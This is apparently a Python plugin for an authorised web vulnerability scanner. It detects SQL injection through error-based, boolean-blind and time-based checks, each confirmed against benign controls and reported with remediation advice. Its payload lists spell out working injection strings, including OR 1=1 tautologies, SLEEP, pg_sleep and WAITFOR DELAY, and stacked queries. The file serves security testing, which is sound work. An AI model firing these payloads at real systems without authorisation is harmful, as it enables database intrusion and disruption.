"""SQL injection (Member A, Sprint 3, epic E6) - WSTG-INPV-05, CWE-89, OWASP A03:2021.

Three independent proofs, strongest first. A candidate is VERIFIED only when one of
them holds, so there are no "maybe" SQLi in the report:

  (1) error-based: a quote makes a database error appear that the benign value did not;
  (2) boolean-blind: a TRUE and a FALSE payload return different pages while a control
      pair of two benign-but-different values returns the same page (differential());
  (3) time-based: a sleep payload is slower than the baseline every time, with a clear
      gap (confirm_timing()) - proves blind SQLi even with no visible difference.

Every request goes through the ScopedClient (scope, audit, rate limit, kill switch).
"""
from __future__ import annotations

import re

from warden.attack.base import AttackPlugin, Point
from warden.attack.verify import confirm_timing, differential, timed
from warden.core.plugin import Context, FindingOut, PluginMeta, Target, register

# Database error signatures (several engines). Kept specific to avoid false positives.
ERROR_SIGNS = re.compile(
    r"SQL syntax|you have an error in your SQL|sqlite3\.OperationalError|"
    r"sqlalchemy\.exc\.|unrecognized token|unterminated quoted|near \"[^\"]*\": syntax error|"
    r"psycopg2\.|PostgreSQL.*(ERROR|error)|pg_query|ORA-\d{5}|quoted string not properly terminated|"
    r"Microsoft OLE DB|ODBC SQL|SQLServer JDBC|SQLSTATE\[|Unclosed quotation mark|"
    r"Warning:\s+mysqli?_|valid MySQL result|MySqlException", re.I)

BASE = "warden"                                    # a benign, almost-certainly-absent value
CTRL_A, CTRL_B = BASE + "aa11", BASE + "bb22"      # two benign-but-different controls

# (name, error, true, false) payload suffixes appended to a benign base value.
FAMILIES = [
    ("single-quote string", "'", "' OR '1'='1", "' OR '1'='2"),
    ('double-quote string', '"', '" OR "1"="1', '" OR "1"="2'),
    ("numeric", "'", " OR 1=1", " AND 1=2"),
]
# time-based payloads per engine; SQLite has no sleep (correctly stays unverified there).
TIME_PAYLOADS = [
    ("MySQL", "' OR SLEEP({d})-- -", "' AND SLEEP({d})-- -"),
    ("PostgreSQL", "' OR pg_sleep({d})-- -", "'; SELECT pg_sleep({d})-- -"),
    ("MSSQL", "'; WAITFOR DELAY '0:0:{d}'-- -", "' WAITFOR DELAY '0:0:{d}'-- -"),
]
TIME_DELAY = 3


@register
class Sqli(AttackPlugin):
    meta = PluginMeta(id="web.sqli", name="SQL injection", category="web_vulns",
                      intensity="intrusive", wstg=("WSTG-INPV-05",),
                      description="Error-based, boolean-blind and time-based SQL injection, each proven.")

    def attack(self, point: Point, ctx: Context) -> list[FindingOut]:
        base_resp = self.baseline(point, ctx)
        base_has_error = base_resp is not None and bool(ERROR_SIGNS.search(base_resp.text))

        # (1) error-based
        if not base_has_error:
            for _label, errp, _t, _f in FAMILIES:
                r = self.send(point, BASE + errp, ctx, plugin=self.meta.id)
                if r is not None and ERROR_SIGNS.search(r.text):
                    sig = ERROR_SIGNS.search(r.text).group(0)
                    return [self._finding(point, "error-based", "critical",
                                          f"A database error ('{sig}') appeared when a quote was injected "
                                          f"into '{point.name}', but not with a benign value. The input "
                                          f"reaches the SQL query unescaped.",
                                          [_ev(r, f"injected: {BASE + errp}"), _ev(base_resp, "benign baseline")])]

        # (2) boolean-blind
        for label, _e, truep, falsep in FAMILIES:
            tr = self.send(point, BASE + truep, ctx, plugin=self.meta.id)
            fa = self.send(point, BASE + falsep, ctx, plugin=self.meta.id)
            c1 = self.send(point, CTRL_A, ctx, plugin=self.meta.id)
            c2 = self.send(point, CTRL_B, ctx, plugin=self.meta.id)
            res = differential(tr, fa, c1, c2)
            if res.verified:
                return [self._finding(point, f"boolean-blind ({label})", "critical",
                                      f"A TRUE payload ('{BASE + truep}') and a FALSE payload "
                                      f"('{BASE + falsep}') returned different responses ({res.reason}), "
                                      f"while two benign controls returned the same response. The parameter "
                                      f"'{point.name}' alters the SQL boolean logic.",
                                      [_ev(tr, "TRUE payload"), _ev(fa, "FALSE payload"),
                                       _ev(c1, "control A"), _ev(c2, "control B")])]

        # (3) time-based (only if still blind; bounded)
        for engine, ptrue, _ in TIME_PAYLOADS:
            payload = BASE + ptrue.format(d=TIME_DELAY)
            res = confirm_timing(lambda p=payload: timed(lambda: self.send(point, p, ctx, timeout=TIME_DELAY + 8)),
                                 lambda: timed(lambda: self.send(point, BASE, ctx, timeout=TIME_DELAY + 8)),
                                 TIME_DELAY, rounds=3)
            if res.verified:
                return [self._finding(point, f"time-based ({engine})", "critical",
                                      f"A sleep payload ('{payload}') delayed the response consistently "
                                      f"({res.reason}) while the baseline stayed fast. Blind SQL injection.",
                                      [{"request": f"{point.method} {point.label()} with {payload}",
                                        "response": f"baseline ~{res.baseline_median:.2f}s, "
                                                    f"injected ~{res.injected_median:.2f}s", "note": "timing proof"}])]
        return []

    def _finding(self, point: Point, method: str, severity: str, desc: str, evidence: list) -> FindingOut:
        return FindingOut(
            title=f"SQL injection in '{point.name}' ({method})",
            severity=severity, url=point.url, status="verified",
            description=f"{point.method} {point.path_template} - {desc}",
            remediation=("Use parameterised queries / prepared statements (bound parameters), never string "
                         "concatenation. Apply least-privilege DB accounts and validate input types."),
            wstg=list(self.meta.wstg), cwe=[89], owasp=["A03:2021-Injection"],
            evidence=evidence,
            data={"parameter": point.name, "location": point.location, "method": point.method,
                  "technique": method})


def _ev(resp, note: str) -> dict:
    if resp is None:
        return {"request": "", "response": "", "note": note + " (no response)"}
    req = resp.request
    return {"request": f"{req.method} {req.url}",
            "response": f"HTTP {resp.status_code}\n{resp.text[:600]}", "note": note}
